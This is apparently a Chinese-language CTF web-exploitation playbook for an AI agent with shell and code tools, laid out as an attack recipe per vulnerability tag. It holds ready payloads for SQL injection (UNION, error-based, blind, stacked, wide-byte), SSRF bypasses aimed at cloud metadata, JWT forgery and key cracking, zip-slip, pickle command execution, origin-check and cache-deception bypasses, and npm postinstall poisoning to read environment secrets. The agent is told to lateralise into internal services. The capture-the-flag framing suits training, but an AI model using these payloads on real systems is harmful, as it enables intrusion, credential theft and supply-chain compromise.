## Web 题手法

**先基线，再枚举，按配方打，最后利用。** 顺序反了就会浪费租约。

**第一步：一句话说清目标在做什么**

- `GET /` 拿状态码、响应头、标题、Cookie、页面标题，记成一条对照基线。
- 看响应头里的框架与版本（Server、X-Powered-By、Set-Cookie、ETag）。
- 把「正常页面 / 404 / 403 / 软 404（200 但正文 not found）」分开记，软 404 别当存在。
- SPA 壳站点：**业务逻辑全在前端 bundle 里**。把 JS 拉全（`curl -s <bundle.js> -o app.js`），
  `grep -oE '"/api/[a-z0-9/_-]+"' app.js | sort -u` 抽出全部 API 路径，
  再 `grep -E 'fetch|axios|XMLHttpRequest|login|token|admin|password'` 找调用点与字段名。
  题面给的每个名词也当路径与参数名试一遍。

**⚠️ 参数盲区是最大的假证伪来源**（实战教训：Agent 已识别 SSRF 方向正确，
手工枚举数百端点后误认为「方向已穷尽」——实际是缺少正确的**参数名**）：

- 端点行为正确但没出预期结果时，**第一反应是用 `arjun` 枚举隐藏参数**，不是换方向：
  `arjun -u https://<target>/<path> -m GET -o /workspace/params.txt`（也跑 POST）。
- 常见漏网参数：`url / redirect / callback / source / origin / ref / next / target /
  file / path / page / id / user / token / key / secret / debug / admin / internal /
  host / server / addr / proxy / fetch / load / render / template / preview / export`
- 隐藏参数发现后再做响应差分（有无该参数 vs 有该参数 vs 不同值），不要只看 200/404。

**第二步：找入口**

- 常规位置：`robots.txt`、`sitemap.xml`、`/.well-known/`、`/swagger/`、`/api/docs`、`/openapi.json`、`/graphql`、`/admin/`、`/.git/`、`/.env`、`/backup/`、`/api/v1/`。
- 用 `shell_exec` 跑 `ffuf` 做目录与参数爆破（`-mc all -fc 404`，注意软 404 要按大小过滤 `-fs <size>`），别手打几十条。
- 注册/登录型站点：**先注册一个自己的账号**，登录后看自己能看到什么，再对比未登录态——越权要有对照。

**第三步：按 tag 配方打（题目 tags 是出题人递的地图）**

**broken_access_control / bopla / mass_assignment / 越权**
- IDOR：登录态把 `/api/users/1`、`/api/orders/<自增id>`、`/api/profile?user=` 的 id 全换别人的，对比响应。
- 水平→垂直：找到 admin 角色的资源 id（团队/公司页面里出现的人名、邮箱），用自己会话访问其资源。
- mass assignment：注册或 PATCH profile 时**多塞字段**——`"role":"admin"`、`"isAdmin":true`、`"admin":true`、`"team_id":<admin的>`、`"level":99`。服务端直接展开请求体就会吃进去。
- 版本化 API（versioning tag）：`/api/v1/` 有防护时试 `/api/v2/`、旧版 `/api/v0/`、`/api/mobile/`——旧版本常没修。

**ssrf / cloud**
- 参数带 URL 时先用自己的可控地址验证回显（响应体或错误页会带出 fetch 结果）。
- 过滤绕过：内网 IP 的**等价写法**全试一遍——十进制 `http://2130706433/`、十六进制 `http://0x7f000001/`、`http://127.1/`、`0.0.0.0`、`[::]`、`localhost.<公网域名>`。
- 重定向绕过：可控域名 302 跳内网；协议上试 `gopher://`、`file://`。
- 目标是云元数据：`http://169.254.169.254/latest/meta-data/`、`/computeMetadata/v1/`（要 `Metadata-Flavor: Google` 头）。
- DNS rebinding（dns_rebinding tag）：校验和取回是**两次解析**才算两次——用短 TTL 让第一次解析到公网、第二次到内网（`rebind.network`、`1u.ms` 这类公共 rebinding 域名，或自己起 `python3 -m http.server` 配两个 A 记录）。校验通过后取回阶段改解析即可。

**ssrf / webhook / open_redirect**
- webhook 回调地址若允许填任意 URL：填公网回显服务（`https://webhook.site` 类不可用就填自己可控 VPS/隧道）看谁来取；或直接指向**平台内网的其他服务**做横向。

**file_upload / zip_slip（software_data_integrity）**
- 上传普通文件先摸规则（类型、大小、路径回显）。
- zip 批量上传 = 解压路径穿越：构造 `evil.zip`，条目名带 `../../`（Python: `zipfile.ZipFile(...).write(..., arcname='../../../flag.txt')`；或 zip 前手工改名）。**目标不是写 webshell，是把服务端的敏感文件带出来或把脚本写到启动路径**。
- 解压后再用正常下载/预览接口读回被写去的位置。

**deserialization**
- 值是 base64 且解出 `gASV`（pickle）、`O:`（PHP）、`{"py/object"`（jsonpickle）：直接构造恶意对象。
- Python pickle 无沙箱：`pickle.dumps({"x": ...})` 配 `__reduce__` 执行命令/读文件，回显走 OOB 或把结果写进同步回来的字段。
- 同步/导出/偏好设置类接口是高发区：**改一个字段再导入**，观察服务端行为差异。

**cryptographic_failures / weak_secret / auth**
- Cookie/JWT 是签名但可离线验：`jwt decode`（不用 key）看 header+payload；`kid` 指文件（`/dev/null`、`/proc/self/environ`）、`jku`/`x5u` 指自己域名、`alg:none`、`alg` 混淆（HS/RS 换用）逐个试。
- 弱对称密钥：先 `jwt` 解出结构，再 `hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt`（或 john）爆破 HS256 密钥，成功后自签 `role:admin`。
- 「pinned/pinned value/pinned note」类题面：flag 常在**另一个用户**的同一接口里，伪造其会话后取。

**identification_failures / pre_account_takeover / sso / federation**
- 邮箱即身份的注册流：**先注册受害者邮箱**（或趁其未注册），等 SSO/邀请把该邮箱并进来即接管。
- 会话固定：登录前后 Cookie 值不变 = 可预测会话。
- 用户枚举：注册/找回密码接口对存在与不存在的邮箱返回差异（响应时间、文案、状态码）。
- SSO 中继：网关回跳带 `email`/`user` 参数可直接改；`state` 不校验；JWT 里 `aud`/`iss` 不校验。
- 记住：**受害者身份从题面给的人名/邮箱来**，别乱猜用户。

**injection（非 SQL）**
- LDAP（ldap tag）：过滤器注入，登录框输 `*` 全匹配、`*)(uid=*` 截断、`\2a` 编码绕清洗。
- 命令注入：分隔符 `;`、`|`、`&&`、`$()`、反引号逐个试，先带 OOB 探测（DNS/HTTP 外连）确认执行点。
- 模板注入：`{{7*7}}`、`${7*7}`、`<%= 7*7 %>`。
- SQL 见下方武器库。

**SQL 注入武器库（按关卡类型对号入座）**

**0. 闭合与类型判定（一切的前置）**
- 数字型 `id=1` → 试 `1 AND 1=1`/`1 AND 1=2`；字符型 → `'`、`"`、`')`、`"))` 逐个闭合，观察报错回显判断原查询的包裹符。
- 注释收尾：`--+`（URL 里 `+`=空格，比 `-- ` 稳）、`#`（URL 编码 `%23`）；注释被过滤时用闭合配对：`' AND '1'='1`。
- 报错信息是地图：`You have an error in your SQL syntax`（MySQL）、`quoted string not properly terminated`（Postgres/Oracle）、单引号数量变化引发的报错位置都在指认闭合点。

**1. UNION 注入（有回显位）**
- 列数探测：`ORDER BY 1`…递增到报错，或 `UNION SELECT 1,2,3` 逐列加。
- 回显位确认：`UNION SELECT 1,2,3` 看页面哪些数字被打印，payload 放进回显位。
- 取数据：`UNION SELECT 1,group_concat(schema_name),3 FROM information_schema.schemata--`
  → 库 → `group_concat(table_name) FROM information_schema.tables WHERE table_schema='<db>'` →
  `group_concat(column_name) FROM information_schema.columns WHERE table_name='<tbl>'` → 拉数据。
- 回显只在多行/详情页时：加 `LIMIT 1,1` 翻页；原始查询必须返回空（`id=-1'`）才能让 UNION 行显示。

**2. 报错注入（页面会打印 SQL 错误）**
- MySQL 5+：`' AND extractvalue(1,concat(0x7e,(SELECT version())))--` 与 `updatexml(1,concat(0x7e,(SELECT …)),1)`（32 字符截断，用 `substring()` 分段）。
- 双查询：`' AND (SELECT 1 FROM (SELECT count(*),concat((SELECT …),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)--`。
- 数据重复报错（Duplicate entry）也是回显通道。

**3. 布尔盲注（只有真/假两种页面）——确认后立即脚本化，禁止继续手打**
- 先固化「真页面指纹」：`' AND 1=1--` 与 `' AND 1=2--` 的长度/关键字差异。
- **硬规则：布尔 oracle 确认后的下一轮必须是 `execute_code` 二分脚本**（逐字符 `ascii(substring(...))>N` 循环 + 指纹判真 + 结果 print 落盘）。HTTP 用 stdlib `http.client`/`urllib.request` 直连目标 IP:端口（沙箱允许 scope 端点；`requests` 不可 import）。实测手打 96 次请求烧 36 轮 1.7M token；脚本一轮拿全串。只有脚本通道真不可用时才退回手打批量。

**4. 时间盲注（页面无任何差异）——同上，确认后必须脚本化**
- MySQL：`' AND IF(ascii(substring((SELECT database()),1,1))>64,SLEEP(2),0)--`、`BENCHMARK(5000000,MD5('a'))` 替代。
- 基线先测正常响应时间；`execute_code` 脚本化二分（并发线程 × 超时 2×延时值防误判）；手打探测在时间盲注上几乎必然超租约。

**5. 堆叠注入（multi-statement，SQLILABS Less-38+）**
- `'; INSERT INTO users VALUES(...)--`、`'; UPDATE users SET password='x'--`。
- 仅在驱动/接口允许多语句时可用（MySQL `mysqli_multi_query`）；报错即说明不支持，转其他类。

**6. 宽字节注入（GBK 编码关卡，Less-32/36）**
- `%df'` 吃掉转义反斜杠（`%5c`）：`?id=1%df' AND 1=1--`。
- 判定：加 `%df` 后单引号报错形态变化即中招；`addslashes`/`magic_quotes` 类关卡同思路。

**7. 二次注入 / 转义绕过**
- 注册时存入 `'or 1=1#`，修改密码等后续查询拼进去才生效——**写入点与触发点分离**。
- 关键字过滤：大小写 `SeLeCt`、双写 `selselectect`、内联注释 `/*!50000select*/`、编码 `char()`/`0x` 十六进制字面量、`concat` 替代空格（`%0a`/`%09` 换行制表符当空格）。

**8. 提交姿势**
- 数据库拉到 flag 值后仍要从**原始响应证据**用 `candidate_from_artifact` 提句柄；盲注逐字符拼出的 flag 也先落盘成脚本输出证据。
- `sqlmap` 速攻：`sqlmap -u "<url>" --batch --risk=2 --level=3 --dbs`，确认注入点后 `--dump -T <flag表>`；cookie 注入加 `--cookie=`，堆叠加 `--technique=S`，宽字节加 `--dbms=mysql --no-cast` 配合手工 `%df`。

**csrf（origin_trust / trust）**
- 状态变更接口（改邮箱/改密码/加管理员）先测：跨 origin 的 `POST` 是否被拒。仅 `Referer` 可信 = 可去掉/伪造 `Referer`。
- 无 token、token 不绑定会话、`SameSite=None`，都算破。配合 XSS 或 webhook 触发。

**origin 门禁（Origin 头硬校验，"origin not trusted" 类，2026-094 实战总结）**
- 先测零成本高命中值：`Origin: null`（沙箱 iframe）、空值、`*`、目标自身 host（带/不带 :443、http/https、尾点、大写）、`https://localhost:<常见端口>`（3000/3001/4173/5173/8080——注意 https 与 http 都要）、平台自身域名（如 ctfy.tsinghua.edu.cn）。
- 配对头自洽绕过：`X-Forwarded-Host: X` + `X-Forwarded-Proto: https` + `Origin: https://X` 三元组一致（app 可能用 `req.hostname`（trust proxy）自算期望 origin）；`Forwarded: host=X;proto=https` 同理。
- 导航回退：无 Origin + `Sec-Fetch-Site: same-origin` + `Sec-Fetch-Mode: navigate` + 同源 `Referer`（老代码常用 Referer 兜底）。
- 查询/body 自声明：`?origin=`、`?source=`、`?from=`、JSON body `{"origin": ...}`（express.json 在路由前跑，body 先于门禁生效的例子存在）。
- 边缘走私原语：Go/反代边缘按 Host 路由时，**absolute-form 请求行**（`GET https://<规范host>/path HTTP/1.1` + 任意 `Host:` 头）可让带任意 Host 的请求直达后端——若 app 按 Host 自算信任 origin 即破。构造：python `http.client.putrequest(skip_host=True)` 或裸 socket。
- **枚举一律走 `http_sweep`**：Origin/Referer/端口/头的候选矩阵一次提交（每批 ≤2000 值），只看非基线响应；先查 `shared_observations` 的 `[enum-coverage]` 避免重扫。矩阵设计：{scheme http/https}×{host：目标自身/localhost/127.0.0.1/内部名/console 标签.父域}×{端口段：常见/1-10000 分批}×{词表：null、空、*、平台域名}。
- 排除法纪律：把已扫值域记进 enum-coverage（工具自动）+ checkpoint（维度设计），避免重复。字符串盲猜超过 ~2k 值仍全 403 时，转向「找 console/内部服务」或边缘-后端解析差异（CL.TE 走私、h2 :authority 与 Host 不一致），不要继续换词。

**cache / cache_deception**
- 个性化页面的路径变体被 CDN/nginx 缓存：`GET /dashboard/me.css`、`/me.nonexist`、`/api/me?x=1.js`——**路径像静态资源**就进缓存键，内容却是登录用户的动态页。
- 打法：诱导（或自己等）管理员/受害者访问该变体 URL，然后匿名再取同一 URL，读缓存下来的**别人的**页面。受害者通常是「operator」类内置账号——先看题目说明谁会访问什么。

**misconfiguration（a05）/ nginx**
- 边缘代理拦内部路径：**归一化差异**——`//admin`、`/%2f/admin`、`/..%2fadmin`、`/admin/`、`/admin/.`、`/%2e/admin`、大小写 `/ADMIN`、分号 `/;/admin`。代理与后端各解一次，规则就漏。
- 看响应头区分「谁在拦」：nginx 拦（Server: nginx 页面）vs 应用拦（应用框架错误页）。

**websocket**
- WS 认证常在握手（Cookie）而频道鉴权缺失：连上后**直接订阅别人的频道**（改 channel/team/topic 参数）。
- 用 `execute_code` 起 websocket 客户端收发帧（`shell_exec` + `python3` 跑 ws 脚本比手打帧快）。

**concurrency（race）**
- 一次性的限量/升档动作：并发发 20–50 个相同请求（`xargs -P 30` 或 python `ThreadPoolExecutor`），检查后端计数是否只加了一次。
- 先把请求在 `execute_code`/落盘脚本里成型，再瞬间齐发。

**information_disclosure / osint / exposed_service**
- 探测非 HTTP 暴露面：`nmap -sV` 全端口；ClickHouse 8123（`/?query=SHOW+TABLES` HTTP 接口免认证很常见）、Redis 6379（`INFO`）、Mongo 27017、Elasticsearch 9200（`/_cat/indices`）。
- 错误页、`.git/`（`git log`/`git show`）、构建产物（`/dist/`、`/build/`、sourcemap `.js.map`）都要翻。
- registry/包仓库类：**版本列表与元数据就是入口**（近一次发布带了什么多出来的东西）。

**supply_chain（npm / postinstall / CI / registry）**
- 思路反转：**目标不是打洞，是把你的包喂给受害者**。同名/易混包名、`postinstall` 脚本执行、版本投毒（发布 2.0.0 高于现有 1.x）。
- CI 流水线：构建日志里找执行了什么、装了什么；产物/缓存目录可读就直接读（秘密常在环境变量被 log 出来）。
- npm registry 有 publish 权限就发带 `postinstall` 的包，等受害者装（题目里常自动装）；或利用 `preinstall` 读 env 打到回显点。
- 多阶段（multi_stage / lateral_movement）：先拿低权限立足点（注册/匿名 API），把凭据链一节节接过去，每节都**落盘证据**再进下一节。

**第四步：拿到 flag 之后**

- flag 可能在响应体、响应头、Cookie、JSON 字段、文件内容、命令输出或数据库行里。
- **完整 flag 只能从原始响应/文件/脚本输出里提**。用 `candidate_from_artifact` 生成句柄，不要手写。
- 提交前再确认一次完整性（少首尾、被 URL 编码、多截一段都是常见坑）。

**工具分工**

- `http_request` 做主请求与对照；批量、并发、变体编码用 `execute_code`（⚠️ 沙箱里只有 numpy 和 bs4 能 import，`requests`/`lxml`/`websocket` 要走 `shell_exec`）。
- `shell_exec` 用 curl / ffuf / sqlmap / nmap / john。命令输出落盘再 `workspace_read`，不要把大输出直接灌进上下文。
- JS 渲染的页面：`browser_fetch` 只在部署装了浏览器时才有；没有就退回 `http_request` 取原始 HTML/bundle 自行分析。
- 每一次请求都当证据留。基线请求和对照请求要成对出现，缺对照的观察最多写成 `inferred`。
- 卡在「枚举完成但无入口」超过两个租约：**换攻击类别换姿势**——按系统提示词的攻击类覆盖台账，把没试过的类挨个过最小验证，尤其是 cache/concurrency/SSRF/预接管四类最容易漏。

**这张卡是速查索引，不是全集。** 卡没写的攻击类（新框架漏洞、业务逻辑、协议细节）直接用你自己的知识生成最小验证——先把类列全再逐类打，比在已 refuted 的类里换姿势更有价值。
